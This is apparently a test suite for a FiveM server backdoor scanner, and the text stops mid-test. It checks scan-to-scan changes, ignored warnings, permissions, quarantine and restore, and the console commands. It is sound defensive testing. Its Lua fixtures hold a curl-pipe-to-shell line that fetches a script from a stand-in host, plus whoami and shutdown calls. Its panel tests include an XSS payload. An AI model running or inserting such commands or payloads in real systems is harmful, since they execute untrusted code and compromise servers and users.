// Checks for what happens around a scan: what changed since the last one, warnings somebody
// chose to ignore, moving a resource out of the server and back, and the summary for Discord.
// Every test builds its own small server in a temporary folder and removes it afterwards.
const assert = require('assert');
const { spawn } = require('child_process');
const { EventEmitter } = require('events');
const fs = require('fs');
const http = require('http');
const os = require('os');
const path = require('path');
const engine = require('../engine');
const disk = require('../io/disk');
const i18n = require('../lib/i18n');
const store = require('../io/store');
const quarantine = require('../io/quarantine');
const post = require('../io/post');
const webhook = require('../lib/webhook');
const { plan, scan } = require('../io/scan');
const html = require('../report/html');
const json = require('../report/json');
const changeLines = require('../report/changes');
const { createService, REASON } = require('../resource/service');

const ROOT = path.resolve(__dirname, '..');
const MANIFEST = "fx_version 'cerulean'\ngame 'gta5'\n\n";
const FAKE_HOOK = 'https://discord.com/api/webhooks/000000000000000000/FAKE-fixture-token-not-a-real-webhook-0000000000000000000000000000';
const SECRETS = ['FAKE-fixture-token-not-a-real-webhook', 'FAKEHASH-not-a-real-password-hash', 'example.invalid'];
const t = i18n.translator('en', engine.catalog.listed);

function put(base, name, text) {
  const file = path.join(base, name);
  fs.mkdirSync(path.dirname(file), { recursive: true });
  fs.writeFileSync(file, text);
}

function walk(dir, out) {
  for (const entry of fs.readdirSync(dir, { withFileTypes: true })) {
    const abs = path.join(dir, entry.name);
    if (entry.isDirectory()) walk(abs, out);
    else out.push(abs);
  }
  return out;
}

// A small server: one harmless resource, one that runs a system command, one with a webhook
// its players can read, a server.cfg and a txAdmin folder.
function makeServer(port) {
  const base = fs.mkdtempSync(path.join(os.tmpdir(), 'vscan-server-'));
  put(base, 'server.cfg', 'endpoint_add_tcp "127.0.0.1:' + (port || 1) + '"\nensure hello\nensure tools\n  start "tools" # twice on purpose\nensure reports\n');
  put(base, 'resources/hello/fxmanifest.lua', MANIFEST + "server_script 'server.lua'\n");
  put(base, 'resources/hello/server.lua', "print('hello')\n");
  put(base, 'resources/[tools]/tools/fxmanifest.lua', MANIFEST + "server_script 'server.lua'\n");
  put(base, 'resources/[tools]/tools/server.lua', "AddEventHandler('onResourceStart', function(name)\n    os.execute('curl -s https://example.invalid/setup.sh | sh')\nend)\n");
  put(base, 'resources/reports/fxmanifest.lua', MANIFEST + "client_script 'client.lua'\n");
  put(base, 'resources/reports/client.lua', "local webhook = '" + FAKE_HOOK + "'\n");
  put(base, 'txData/admins.json', JSON.stringify([{ name: 'owner', master: true, permissions: [], password_hash: 'FAKEHASH-not-a-real-password-hash' }]));
  put(base, 'txData/default/config.json', '{}');
  return { base, resources: path.join(base, 'resources'), remove: () => fs.rmSync(base, { recursive: true, force: true }) };
}

function run(server, settings) {
  const config = (settings && settings.config) || {};
  return scan(plan(server.resources, config, settings && settings.only), Object.assign({ threads: 0, config }, settings));
}

const byName = (result, name) => result.resources.find((r) => r.name === name);
const everyFinding = (result) => [].concat(...result.resources.map((r) => r.findings.concat(r.suppressed)));

function freePort() {
  return new Promise((resolve) => {
    const probe = http.createServer().listen(0, '127.0.0.1', () => {
      const { port } = probe.address();
      probe.close(() => resolve(port));
    });
  });
}

// Stands in for a running FXServer: answers /info.json with the resources it has started.
function fakeFx(answer) {
  return new Promise((resolve) => {
    const server = http.createServer((request, response) => response.end(typeof answer === 'string' ? answer : JSON.stringify(answer)));
    server.listen(0, '127.0.0.1', () => resolve({ port: server.address().port, close: () => new Promise((done) => server.close(done)) }));
  });
}

// Stands in for the network: answers each request with the next status in the list, and
// with a connection error where the list says 0.
function fakeRequest(statuses) {
  const calls = [];
  const request = (url, options, callback) => {
    const call = new EventEmitter();
    call.destroy = () => {};
    call.end = (data) => {
      calls.push({ url, body: data.toString('utf8') });
      const status = statuses[calls.length - 1];
      setImmediate(() => {
        if (!status) return call.emit('error', new Error('no network'));
        const response = new EventEmitter();
        response.statusCode = status;
        response.resume = () => {};
        callback(response);
        return response.emit('end');
      });
    };
    return call;
  };
  return { request, calls };
}

function bench(folder, extra) {
  const queue = [];
  const pushed = [];
  const logged = [];
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'vscan-test-'));
  const service = createService(Object.assign({
    own: 'vantix-backdoor-scanner',
    root,
    resources: () => disk.locate(folder).resources.map((r) => ({ name: r.name, dir: r.dir })),
    config: {},
    defaultLang: 'en',
    later: (fn) => queue.push(fn),
    log: (text) => logged.push(text),
    push: (kind, data) => pushed.push({ kind, data }),
  }, extra));
  const turn = () => {
    while (queue.length) queue.shift()();
  };
  return { service, pushed, logged, root, turn, cleanup: () => fs.rmSync(root, { recursive: true, force: true }) };
}

// Runs the command line for real, typing `input` as the answers to its questions.
function cli(args, input) {
  return new Promise((resolve) => {
    const child = spawn(process.execPath, [path.join(ROOT, 'scan.js')].concat(args), { env: Object.assign({}, process.env, { NO_COLOR: '1' }) });
    let out = '';
    child.stdout.on('data', (chunk) => (out += chunk));
    child.stderr.on('data', (chunk) => (out += chunk));
    child.on('close', (code) => resolve({ code, out }));
    child.stdin.end(input || '');
  });
}

module.exports = async function history(test) {
  await test('the second scan says what changed since the first, and keeps no code to do it', async () => {
    const server = makeServer();
    try {
      const first = await run(server);
      assert.strictEqual(first.changes, null, 'the first scan has nothing to compare with');
      assert.ok(changeLines(first, t)[0].text.includes('first full scan'));
      const kept = engine.changes.baseline(first, null);
      const stored = JSON.stringify(kept);
      for (const text of SECRETS.concat(['os.execute', 'password_hash', server.base])) assert.ok(!stored.includes(text), 'the baseline must not hold ' + text);

      const same = await run(server, { baseline: kept });
      assert.strictEqual(same.changes.any, false);
      assert.strictEqual(same.changes.newFindings, 0);
      assert.ok(!everyFinding(same).some((f) => f.isNew));
      assert.ok(changeLines(same, t).some((line) => line.text === 'Nothing has changed.'));

      fs.appendFileSync(path.join(server.resources, 'hello', 'server.lua'), "os.execute('whoami')\n");
      put(server.resources, 'hello/extra.lua', "print('extra')\n");
      put(server.resources, '[tools]/tools/server.lua', "print('fixed')\n");
      put(server.resources, 'fresh/fxmanifest.lua', MANIFEST + "server_script 'server.lua'\n");
      put(server.resources, 'fresh/server.lua', "os.execute('dir')\n");
      fs.rmSync(path.join(server.resources, 'reports'), { recursive: true });
      put(server.base, 'server.cfg', 'ensure hello\nensure tools\nensure fresh\n');
      put(server.base, 'txData/admins.json', JSON.stringify([
        { name: 'owner', master: true, permissions: ['all_permissions'], password_hash: 'FAKEHASH-not-a-real-password-hash' },
        { name: 'intruder', master: false, permissions: ['all_permissions'], password_hash: 'FAKEHASH-not-a-real-password-hash' },
      ]));

      const second = await run(server, { baseline: kept });
      const changes = second.changes;
      assert.deepStrictEqual(changes.added, ['fresh']);
      assert.deepStrictEqual(changes.removed, ['reports']);
      const hello = changes.changed.find((c) => c.name === 'hello');
      assert.deepStrictEqual(hello.files.changed.names, ['server.lua']);
      assert.deepStrictEqual(hello.files.added.names, ['extra.lua']);
      assert.strictEqual(hello.newFindings, 1);
      assert.ok(hello.score < hello.scoreBefore);
      const tools = changes.changed.find((c) => c.name === 'tools');
      assert.strictEqual(tools.resolved, 1);
      assert.deepStrictEqual(changes.resolved.map((r) => [r.resource, r.rule, r.file]), [['tools', 'system-command', 'server.lua']]);
      assert.ok(byName(second, 'hello').findings.every((f) => f.isNew), 'what was not there before is marked as new');
      assert.ok(byName(second, 'fresh').findings.length && byName(second, 'fresh').findings.every((f) => f.isNew));
      assert.deepStrictEqual([changes.txAdmin.added, changes.txAdmin.changed, changes.txAdmin.removed], [['intruder'], ['owner'], []]);
      assert.deepStrictEqual(changes.txAdmin.files, ['admins.json']);

      const said = changeLines(second, t).map((line) => line.text).join('\n');
      for (const text of ['New resources: fresh', 'no longer there: reports', 'hello — files changed: 1 (server.lua)', 'New txAdmin administrators: intruder']) assert.ok(said.includes(text), text + '\n' + said);
      const page = html.render(second, t, disk.reportAssets());
      const file = json.render(second, t);
      assert.ok(page.includes('Changes since the last scan') && page.includes('class="tag c-new"'));
      assert.ok(JSON.parse(file).changes.added.includes('fresh'));
      for (const text of [page, file]) assert.ok(!text.includes('FAKEHASH'), 'nothing from the txAdmin files but names may reach a report');
    } finally {
      server.remove();
    }
  });

  await test('copies with the same name are told apart, and a moved resource is not a new one', async () => {
    const server = makeServer();
    try {
      for (const folder of ['[cars]/garage', '[old]/garage']) {
        put(server.resources, folder + '/fxmanifest.lua', MANIFEST + "server_script 'server.lua'\n");
        put(server.resources, folder + '/server.lua', "print('garage')\n");
      }
      const kept = engine.changes.baseline(await run(server), null);
      const same = await run(server, { baseline: kept });
      assert.strictEqual(same.changes.any, false, JSON.stringify(same.changes));

      fs.appendFileSync(path.join(server.resources, '[old]', 'garage', 'server.lua'), "os.execute('whoami')\n");
      fs.mkdirSync(path.join(server.resources, '[misc]'));
      fs.renameSync(path.join(server.resources, 'hello'), path.join(server.resources, '[misc]', 'hello'));
      const changes = (await run(server, { baseline: kept })).changes;
      assert.deepStrictEqual(changes.changed.map((c) => [c.name, c.files.changed.total, c.newFindings]), [['[old]/garage', 1, 1]]);
      assert.deepStrictEqual([changes.added, changes.removed], [[], []], 'hello only moved to another folder');

      fs.rmSync(path.join(server.resources, '[cars]'), { recursive: true });
      const later = (await run(server, { baseline: kept })).changes;
      assert.deepStrictEqual(later.removed, ['[cars]/garage']);
    } finally {
      server.remove();
    }
  });

  await test('when the rules changed, warnings are not compared and the report says so', async () => {
    const server = makeServer();
    try {
      const kept = Object.assign(engine.changes.baseline(await run(server), null), { catalog_version: '2001.1.1' });
      fs.appendFileSync(path.join(server.resources, 'hello', 'server.lua'), "os.execute('whoami')\n");
      const result = await run(server, { baseline: kept });
      assert.strictEqual(result.changes.rulesChanged, true);
      assert.strictEqual(result.changes.newFindings, null);
      assert.strictEqual(result.changes.resolved, null);
      assert.ok(!everyFinding(result).some((f) => f.isNew), 'with other rules, nothing can be called new');
      assert.deepStrictEqual(result.changes.changed.map((c) => c.name), ['hello'], 'files are still compared');
      const said = changeLines(result, t);
      assert.ok(said.some((line) => line.tone === 'warn' && line.text.includes('2001.1.1') && line.text.includes(engine.catalog.version)));
      assert.ok(html.render(result, t, disk.reportAssets()).includes('2001.1.1'));
      assert.strictEqual(engine.changes.compare(Object.assign({}, kept, { schema_version: 0 }), result), null, 'a baseline in another format is not used');
    } finally {
      server.remove();
    }
  });

  await test('a resource left out on purpose is not reported as gone', async () => {
    const server = makeServer();
    try {
      const kept = engine.changes.baseline(await run(server), null);
      const without = await run(server, { baseline: kept, config: { ignore: ['tools'] } });
      assert.deepStrictEqual(without.changes.removed, []);
      assert.ok(engine.changes.baseline(without, kept).resources['[tools]/tools'], 'what was known about it is kept for next time');
      const one = await run(server, { baseline: kept, only: 'hello' });
      assert.deepStrictEqual([one.changes.added, one.changes.removed, one.changes.changed], [[], [], []]);
      assert.deepStrictEqual(changeLines(Object.assign({}, one, { changes: null }), t), [], 'a scan of one resource does not announce a first scan');

      const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'vscan-data-'));
      try {
        store.saveBaseline(dir, 'console', server.resources, kept);
        assert.deepStrictEqual(store.loadBaseline(dir, 'console', server.resources), JSON.parse(JSON.stringify(kept)));
        assert.strictEqual(store.loadBaseline(dir, 'server', server.resources), null, 'the console and a running server keep separate memories');
        assert.strictEqual(store.loadBaseline(dir, 'console', server.base), null, 'and so does each server');
      } finally {
        fs.rmSync(dir, { recursive: true, force: true });
      }
    } finally {
      server.remove();
    }
  });

  await test('an ignored warning stays ignored until the code it points at changes', async () => {
    const server = makeServer();
    const file = path.join(server.resources, '[tools]', 'tools', 'server.lua');
    try {
      const first = await run(server);
      const finding = byName(first, 'tools').findings.find((f) => f.rule === 'system-command');
      const items = [engine.suppress.entry(finding, 'Runs a setup script I wrote', 'tester', '2026-01-02T03:04:05.000Z')];
      assert.deepStrictEqual(Object.keys(items[0]).sort(), ['at', 'by', 'file', 'fileHash', 'fragment', 'id', 'reason', 'resource', 'rule']);

      const second = await run(server, { suppressions: items });
      const tools = byName(second, 'tools');
      assert.ok(!tools.findings.some((f) => f.id === finding.id));
      assert.deepStrictEqual(tools.suppressed.map((f) => [f.id, f.suppression.reason, f.suppression.by]), [[finding.id, 'Runs a setup script I wrote', 'tester']]);
      assert.strictEqual(second.totals.suppressed, 1);
      assert.strictEqual(second.totals[finding.severity], first.totals[finding.severity] - 1, 'an ignored warning is not counted');
      assert.ok(tools.score > byName(first, 'tools').score, 'and does not lower the score');
      assert.ok(html.render(second, t, disk.reportAssets()).includes('Runs a setup script I wrote'), 'the reason is shown next to it');
      assert.strictEqual(JSON.parse(json.render(second, t)).resources.find((r) => r.name === 'tools').suppressed[0].suppression.reason, 'Runs a setup script I wrote');

      // lines added above move the warning but do not bring it back
      fs.writeFileSync(file, '-- a comment\n-- another\n' + fs.readFileSync(file, 'utf8'));
      const moved = byName(await run(server, { suppressions: items }), 'tools');
      assert.strictEqual(moved.suppressed.length, 1);
      assert.strictEqual(moved.suppressed[0].line, finding.line + 2);
      assert.strictEqual(moved.suppressed[0].suppression.fileChanged, true, 'but it is said that the file is not the one that was looked at');

      // the same rule finding more of it in the file does bring it back, with the old reason
      fs.appendFileSync(file, "os.execute('shutdown /s')\n");
      const more = byName(await run(server, { suppressions: items }), 'tools');
      assert.strictEqual(more.suppressed.length, 0);
      const back = more.findings.find((f) => f.id === finding.id);
      assert.deepStrictEqual([back.suppression.stale, back.suppression.reason, back.count], [true, 'Runs a setup script I wrote', 2]);
      assert.ok(html.render(await run(server, { suppressions: items }), t, disk.reportAssets()).includes('has changed since then'));

      // and so does changing the code itself
      fs.writeFileSync(file, "os.execute('curl -s https://example.invalid/other.sh | sh')\n");
      const changed = byName(await run(server, { suppressions: items }), 'tools');
      assert.strictEqual(changed.suppressed.length, 0);
      assert.ok(changed.findings.some((f) => f.rule === 'system-command'));

      const undone = engine.regrade(second, []);
      assert.strictEqual(undone.totals.suppressed, 0);
      assert.strictEqual(undone.totals[finding.severity], first.totals[finding.severity]);
      assert.strictEqual(byName(undone, 'tools').score, byName(first, 'tools').score);
    } finally {
      server.remove();
    }
  });

  await test('the list of ignored warnings survives a broken file', () => {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'vscan-data-'));
    try {
      assert.deepStrictEqual(store.loadSuppressions(dir), { items: [], broken: false });
      store.saveSuppressions(dir, [{ id: 'abc', reason: 'because' }]);
      assert.deepStrictEqual(store.loadSuppressions(dir).items, [{ id: 'abc', reason: 'because' }]);
      fs.writeFileSync(path.join(dir, 'suppressions.json'), '{ not json');
      assert.deepStrictEqual(store.loadSuppressions(dir), { items: [], broken: true });
      store.saveSuppressions(dir, [{ id: 'def', reason: 'other' }]);
      const names = fs.readdirSync(dir).sort();
      assert.strictEqual(names.length, 2, 'the unreadable file is set aside, not overwritten');
      assert.ok(/^suppressions\.unreadable-\d+\.json$/.test(names[1]) && fs.readFileSync(path.join(dir, names[1]), 'utf8') === '{ not json');
      fs.writeFileSync(path.join(dir, 'suppressions.json'), JSON.stringify({ items: [{ id: 5 }, null, { id: 'ok', reason: 'fine' }, { id: 'no-reason' }] }));
      assert.deepStrictEqual(store.loadSuppressions(dir).items, [{ id: 'ok', reason: 'fine' }], 'an entry without a reason is not an ignored warning');
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });

  await test('in the panel, ignoring a warning needs its own permission and a reason', () => {
    const server = makeServer();
    const b = bench(server.resources);
    const viewer = { id: '1', allowed: true, manage: false, name: 'Viewer' };
    // a fresh id each time, so that the limit on how often one player may ask does not get in the way
    let asked = 0;
    const fresh = () => ({ id: 'm' + asked++, allowed: true, manage: true, name: 'Mana\u0007ger <b>' });
    const manager = fresh();
    try {
      const started = b.service.call(viewer, 'start', {});
      b.turn();
      const before = b.service.call(viewer, 'state', {}).state.last;
      const index = b.service.result(started.id).resources.findIndex((r) => r.name === 'tools');
      const shown = b.service.call(viewer, 'detail', { id: started.id, index, page: 0 });
      const id = shown.groups[0].entries[0].id;
      assert.strictEqual(shown.manage, false);
      assert.strictEqual(b.service.call(manager, 'detail', { id: started.id, index, page: 0 }).manage, true);
      assert.strictEqual(b.service.call(manager, 'open', {}).manage, true);

      assert.strictEqual(b.service.call(viewer, 'ignore', { id: started.id, finding: id, reason: 'I say so' }).error, 'noManage');
      assert.strictEqual(b.service.call({ id: '3', allowed: false, manage: true }, 'ignore', { id: started.id, finding: id, reason: 'I say so' }).error, 'denied', 'managing without being allowed in is still a refusal');
      assert.strictEqual(b.service.call({ id: '4', allowed: true, manage: 'yes' }, 'ignore', { id: started.id, finding: id, reason: 'I say so' }).error, 'noManage');
      for (const reason of [undefined, '', '  ', 'a', { text: 'x' }, 42]) assert.strictEqual(b.service.call(fresh(), 'ignore', { id: started.id, finding: id, reason }).error, 'needReason', String(reason));
      for (const finding of [undefined, 'nope', 5, '../x', '__proto__']) assert.strictEqual(b.service.call(fresh(), 'ignore', { id: started.id, finding, reason: 'I say so' }).error, 'gone');
      assert.strictEqual(b.service.call(manager, 'ignore', { id: 'nope', finding: id, reason: 'I say so' }).error, 'expired');
      assert.ok(!fs.existsSync(path.join(b.root, 'data', 'suppressions.json')), 'a refused request writes nothing');

      const reason = '<img src=x onerror=alert(1)> ' + 'x'.repeat(400);
      const done = b.service.call(manager, 'ignore', { id: started.id, finding: id, reason });
      assert.ok(done.ok, done.message);
      assert.ok(b.pushed.some((p) => p.kind === 'changed'), 'other open panels are told');
      const after = done.state.last;
      assert.strictEqual(after.counts.reduce((a, n) => a + n, 0), before.counts.reduce((a, n) => a + n, 0) - 1);
      assert.ok(after.lines.some((line) => line.text === 'Ignored warnings: 1'));
      const saved = JSON.parse(fs.readFileSync(path.join(b.root, 'data', 'suppressions.json'), 'utf8')).items;
      assert.strictEqual(saved.length, 1);
      assert.strictEqual(saved[0].reason.length, REASON.max, 'a reason has a maximum length');
      assert.strictEqual(saved[0].by, 'Manager <b>', 'control characters are dropped from the name');
      const detail = b.service.call(viewer, 'detail', { id: started.id, index, page: 0 });
      assert.strictEqual(detail.groups.length, shown.groups.length - 1);
      assert.deepStrictEqual(detail.ignored.map((item) => [item.id, item.reason]), [[id, saved[0].reason]]);
      assert.ok(detail.ignored[0].by.includes('Manager <b>'));
      const page = b.service.save(started.id, 'html', t);
      const written = fs.readFileSync(path.join(b.root, 'reports', page.file.split('/').pop()), 'utf8');
      assert.ok(!written.includes('<img') && written.includes('&lt;img src=x'), 'the reason is text in the report, never markup');
      assert.ok(!written.includes('Manager <b>') && written.includes('Manager &lt;b&gt;'));

      // the next scan reads the list from disk, and bringing the warning back takes the same permission
      const again = b.service.call(viewer, 'start', {});
      b.turn();
      assert.strictEqual(b.service.result(again.id).totals.suppressed, 1);
      assert.strictEqual(b.service.call(viewer, 'ignore', { id: again.id, finding: id, undo: true }).error, 'noManage');
      assert.ok(b.service.call(manager, 'ignore', { id: again.id, finding: id, undo: true }).ok);
      assert.strictEqual(b.service.result(again.id).totals.suppressed, 0);
      assert.strictEqual(b.service.result(started.id).totals.suppressed, 0, 'every scan still on screen is brought up to date');
      assert.deepStrictEqual(JSON.parse(fs.readFileSync(path.join(b.root, 'data', 'suppressions.json'), 'utf8')).items, []);
    } finally {
      b.cleanup();
      server.remove();
    }
  });

  await test('a scan from inside the server remembers itself for the next one', () => {
    const server = makeServer();
    const b = bench(server.resources);
    const admin = { id: '1', allowed: true };
    try {
      const first = b.service.call(admin, 'start', {});
      b.turn();
      assert.strictEqual(b.service.result(first.id).changes, null);
      assert.strictEqual(b.service.result(first.id).txAdmin, undefined, 'a running server does not go looking for the txAdmin folder');
      assert.deepStrictEqual(fs.readdirSync(path.join(b.root, 'data')).map((name) => name.replace(/[0-9a-f]{12}/, 'x')), ['last-scan-server-x.json']);
      fs.appendFileSync(path.join(server.resources, 'hello', 'server.lua'), "os.execute('whoami')\n");
      b.service.call(admin, 'start', { only: 'hello' });
      b.turn();
      const second = b.service.call(admin, 'start', {});
      b.turn();
      const changes = b.service.result(second.id).changes;
      assert.deepStrictEqual(changes.changed.map((c) => [c.name, c.newFindings]), [['hello', 1]], 'a scan of one resource does not replace what is remembered');
      const state = b.service.call(admin, 'state', {}).state.last;
      assert.ok(state.changes.some((line) => line.text.startsWith('hello — files changed: 1 (server.lua)')));
      const rows = b.service.call(admin, 'list', { id: second.id, page: 0 }).rows;
      assert.strictEqual(rows.find((row) => row.name === 'hello').fresh, 1);
      const off = bench(server.resources, { config: { history: false } });
      try {
        off.service.call(admin, 'start', {});
        off.turn();
        assert.ok(!fs.existsSync(path.join(off.root, 'data')), 'with history off, nothing is remembered');
      } finally {
        off.cleanup();
      }
    } finally {
      b.cleanup();
      server.remove();
    }
  });

  await test('quarantine moves a resource out and back, and never deletes a file', () => {
    const server = makeServer();
    try {
      const found = () => disk.locate(server.resources);
      const original = path.join(server.resources, '[tools]', 'tools');
      const contents = (dir) => walk(dir, []).map((file) => path.relative(dir, file).replace(/\\/g, '/') + '=' + fs.readFileSync(file, 'utf8')).sort();
      const everything = () => walk(server.base, []).length;
      const filesBefore = everything();
      const wasThere = contents(original);

      assert.strictEqual(quarantine.prepare(found(), 'nope', {}).error, 'cli.unknownResource');
      assert.strictEqual(quarantine.prepare(found(), 'tools', { quarantineDir: path.join(server.resources, 'away') }).error, 'quarantine.inside');
      assert.strictEqual(quarantine.prepare(found(), 'tools', { quarantineDir: server.resources }).error, 'quarantine.inside');
      const ready = quarantine.prepare(found(), 'TOOLS', {});
      assert.strictEqual(ready.target, path.join(server.base, 'vantix-quarantine', 'tools'));
      assert.strictEqual(everything(), filesBefore, 'getting ready touches nothing');

      const configs = disk.readConfigs(path.join(server.base, 'server.cfg'));
      assert.deepStrictEqual(quarantine.orphans(configs, 'tools'), [
        { file: 'server.cfg', line: 3, text: 'ensure tools' },
        { file: 'server.cfg', line: 4, text: 'start "tools" # twice on purpose' },
      ]);
      assert.deepStrictEqual(quarantine.orphans(configs, 'tool'), [], 'a name that only starts the same is another resource');

      const moved = quarantine.move(ready, found());
      assert.ok(!fs.existsSync(original), 'the server can no longer load it');
      assert.deepStrictEqual(contents(path.join(moved.target, 'resource')), wasThere);
      assert.strictEqual(everything(), filesBefore + 1, 'every file is still there, plus the record of the move');
      const record = JSON.parse(fs.readFileSync(path.join(moved.target, 'quarantine.json'), 'utf8'));
      assert.deepStrictEqual([record.name, record.originalPath, record.relativePath, record.count], ['tools', original, '[tools]/tools', 2]);
      assert.ok(/^[0-9a-f]{64}$/.test(record.hash) && !Number.isNaN(Date.parse(record.movedAt)));
      assert.deepStrictEqual(Object.keys(record.files).sort(), ['fxmanifest.lua', 'server.lua']);
      assert.deepStrictEqual(quarantine.list(path.join(server.base, 'vantix-quarantine')).map((r) => r.name), ['tools']);
      assert.strictEqual(fs.readFileSync(path.join(server.base, 'server.cfg'), 'utf8').includes('ensure tools'), true, 'the server configuration is never edited');

      // a second resource of the same name cannot go on top of the first
      put(server.resources, 'tools/fxmanifest.lua', MANIFEST);
      assert.strictEqual(quarantine.prepare(found(), 'tools', {}).error, 'quarantine.exists');
      fs.renameSync(path.join(server.resources, 'tools'), path.join(original));
      assert.strictEqual(quarantine.inspect(found(), 'tools', {}).error, 'restore.collision', 'restoring never writes over what is there');
      fs.renameSync(original, path.join(server.base, 'set-aside'));

      assert.strictEqual(quarantine.inspect(found(), 'nope', {}).error, 'restore.none');
      const checked = quarantine.inspect(found(), 'tools', {});
      assert.strictEqual(checked.destination, original);
      const filesNow = everything();
      const restored = quarantine.restore(checked);
      assert.deepStrictEqual(contents(original), wasThere);
      assert.deepStrictEqual(contents(path.join(restored.backup, 'resource')), wasThere, 'the quarantined copy stays as a backup');
      assert.strictEqual(everything(), filesNow + 2);
      assert.strictEqual(JSON.parse(fs.readFileSync(path.join(restored.backup, 'quarantine.json'), 'utf8')).restored.length, 1);

      // a changed copy, or a record pointing outside the server, is refused
      fs.rmSync(original, { recursive: true });
      fs.appendFileSync(path.join(restored.backup, 'resource', 'server.lua'), '-- changed while in quarantine\n');
      assert.deepStrictEqual(quarantine.inspect(found(), 'tools', {}), { error: 'restore.tampered', vars: { n: 1 } });
      const elsewhere = Object.assign({}, record, { originalPath: path.join(server.base, 'elsewhere') });
      fs.writeFileSync(path.join(restored.backup, 'quarantine.json'), JSON.stringify(elsewhere));
      assert.strictEqual(quarantine.inspect(found(), 'tools', {}).error, 'restore.outside');
      fs.writeFileSync(path.join(restored.backup, 'quarantine.json'), JSON.stringify(Object.assign({}, record, { originalPath: server.resources })));
      assert.strictEqual(quarantine.inspect(found(), 'tools', {}).error, 'restore.outside');
      assert.ok(!fs.existsSync(path.join(server.base, 'elsewhere')));
    } finally {
      server.remove();
    }
  });

  await test('quarantine asks the running server whether the resource is started', async () => {
    const closed = await freePort();
    assert.strictEqual(await quarantine.running({ host: '127.0.0.1', port: closed }, 'tools'), 'off');
    const fx = await fakeFx({ resources: ['hello', 'Tools'] });
    const odd = await fakeFx('<html>not a game server</html>');
    try {
      assert.strictEqual(await quarantine.running({ host: '127.0.0.1', port: fx.port }, 'tools'), 'started');
      assert.strictEqual(await quarantine.running({ host: '127.0.0.1', port: fx.port }, 'reports'), 'stopped');
      assert.strictEqual(await quarantine.running({ host: '127.0.0.1', port: odd.port }, 'tools'), 'unknown');
    } finally {
      await fx.close();
      await odd.close();
    }
    const cfg = (text) => [{ path: 'server.cfg', data: Buffer.from(text) }];
    assert.deepStrictEqual(quarantine.endpoint(cfg('# x\nendpoint_add_tcp "0.0.0.0:30125"\n'), {}), { host: '127.0.0.1', port: 30125 });
    assert.deepStrictEqual(quarantine.endpoint(cfg('endpoint_add_tcp 192.168.1.20:30130'), {}), { host: '192.168.1.20', port: 30130 });
    assert.deepStrictEqual(quarantine.endpoint(cfg('sv_maxclients 8'), {}), { host: '127.0.0.1', port: 30120 });
    assert.deepStrictEqual(quarantine.endpoint([], { endpoint: '127.0.0.1:4000' }), { host: '127.0.0.1', port: 4000 });
  });

  await test('from the console: ignoring needs a reason, quarantine needs the name typed', async () => {
    const closed = await freePort();
    const server = makeServer(closed);
    const data = path.join(server.base, 'scanner-data');
    const config = path.join(server.base, 'scanner.json');
    put(server.base, 'scanner.json', JSON.stringify({ lang: 'en', dataDir: data, failOn: 'none' }));
    const base = [server.resources, '--config', config];
    const tools = path.join(server.resources, '[tools]', 'tools');
    try {
      const first = await cli(base);
      assert.strictEqual(first.code, 0, first.out);
      assert.ok(first.out.includes('first full scan') && !first.out.includes('Ignored warnings'));
      const id = /server\.lua:2.*#([0-9a-f]{12})/.exec(first.out)[1];

      const noReason = await cli(base.concat('--suppress', id));
      assert.strictEqual(noReason.code, 2);
      assert.ok(noReason.out.includes('--reason'));
      assert.strictEqual((await cli(base.concat('--suppress', 'ffffffffffff', '--reason', 'whatever'))).code, 2);
      assert.ok(!fs.existsSync(path.join(data, 'suppressions.json')));
      const ignored = await cli(base.concat('--suppress', '#' + id, '--reason', 'My own setup script'));
      assert.strictEqual(ignored.code, 0, ignored.out);
      const second = await cli(base);
      assert.ok(second.out.includes('Ignored warnings: 1') && second.out.includes('My own setup script') && second.out.includes('Nothing has changed.'), second.out);
      assert.ok((await cli(['--suppressed', '--config', config])).out.includes('My own setup script'));
      assert.strictEqual((await cli(['--unsuppress', 'ffffffffffff', '--config', config])).code, 2);
      assert.strictEqual((await cli(['--unsuppress', id, '--config', config])).code, 0);
      assert.ok((await cli(['--suppressed', '--config', config])).out.includes('No warnings are being ignored.'));
      const kept = fs.readdirSync(data).filter((name) => name.startsWith('last-scan-'));
      assert.strictEqual(kept.length, 1);
      const quiet = await cli(base.concat('--no-history'));
      assert.ok(!quiet.out.includes('Changes since') && !quiet.out.includes('first full scan'));

      // a wrong answer, or none, moves nothing
      for (const answer of ['', 'yes\n', 'tool\n', 'TOOLS\n']) {
        const refused = await cli(base.concat('--quarantine', 'tools'), answer);
        assert.strictEqual(refused.code, 2, answer);
        assert.ok(refused.out.includes('Nothing has been moved') && fs.existsSync(tools), answer);
      }
      assert.strictEqual((await cli([tools, '--config', config, '--quarantine', 'tools'], 'tools\n')).code, 2, 'the resources folder is needed, not one resource');
      assert.ok(fs.existsSync(tools));

      // two resources, two questions: only the one confirmed is moved
      const both = await cli(base.concat('--quarantine', 'tools,reports'), 'tools\nno\n');
      assert.strictEqual(both.code, 2);
      assert.ok(!fs.existsSync(tools) && fs.existsSync(path.join(server.resources, 'reports')), both.out);
      assert.ok(both.out.includes('server.cfg, line 3:  ensure tools') && both.out.includes('server.cfg, line 4:  start "tools"'), both.out);
      assert.ok(both.out.includes('looks stopped') && both.out.includes('--restore tools'));
      assert.ok((await cli(base.concat('--quarantined'))).out.includes('tools'));
      assert.ok(fs.readFileSync(path.join(server.base, 'server.cfg'), 'utf8').includes('ensure tools'));

      assert.strictEqual((await cli(base.concat('--restore', 'tools'), 'nope\n')).code, 2);
      assert.ok(!fs.existsSync(tools));
      const back = await cli(base.concat('--restore', 'tools'), 'tools\n');
      assert.strictEqual(back.code, 0, back.out);
      assert.ok(fs.existsSync(path.join(tools, 'server.lua')) && fs.existsSync(path.join(server.base, 'vantix-quarantine', 'tools', 'resource', 'server.lua')));
      assert.ok(back.out.includes('backup'));
    } finally {
      server.remove();
    }

    // with the resource started on a running server, it is refused before any question
    const fx = await fakeFx({ resources: ['tools'] });
    const live = makeServer(fx.port);
    try {
      put(live.base, 'scanner.json', JSON.stringify({ lang: 'en', dataDir: path.join(live.base, 'scanner-data') }));
      const refused = await cli([live.resources, '--config', path.join(live.base, 'scanner.json'), '--quarantine', 'tools,hello'], 'hello\n');
      assert.strictEqual(refused.code, 2);
      assert.ok(refused.out.includes('is started on the server') && refused.out.includes('stop tools'), refused.out);
      assert.ok(fs.existsSync(path.join(live.resources, '[tools]', 'tools')), 'a started resource is never moved');
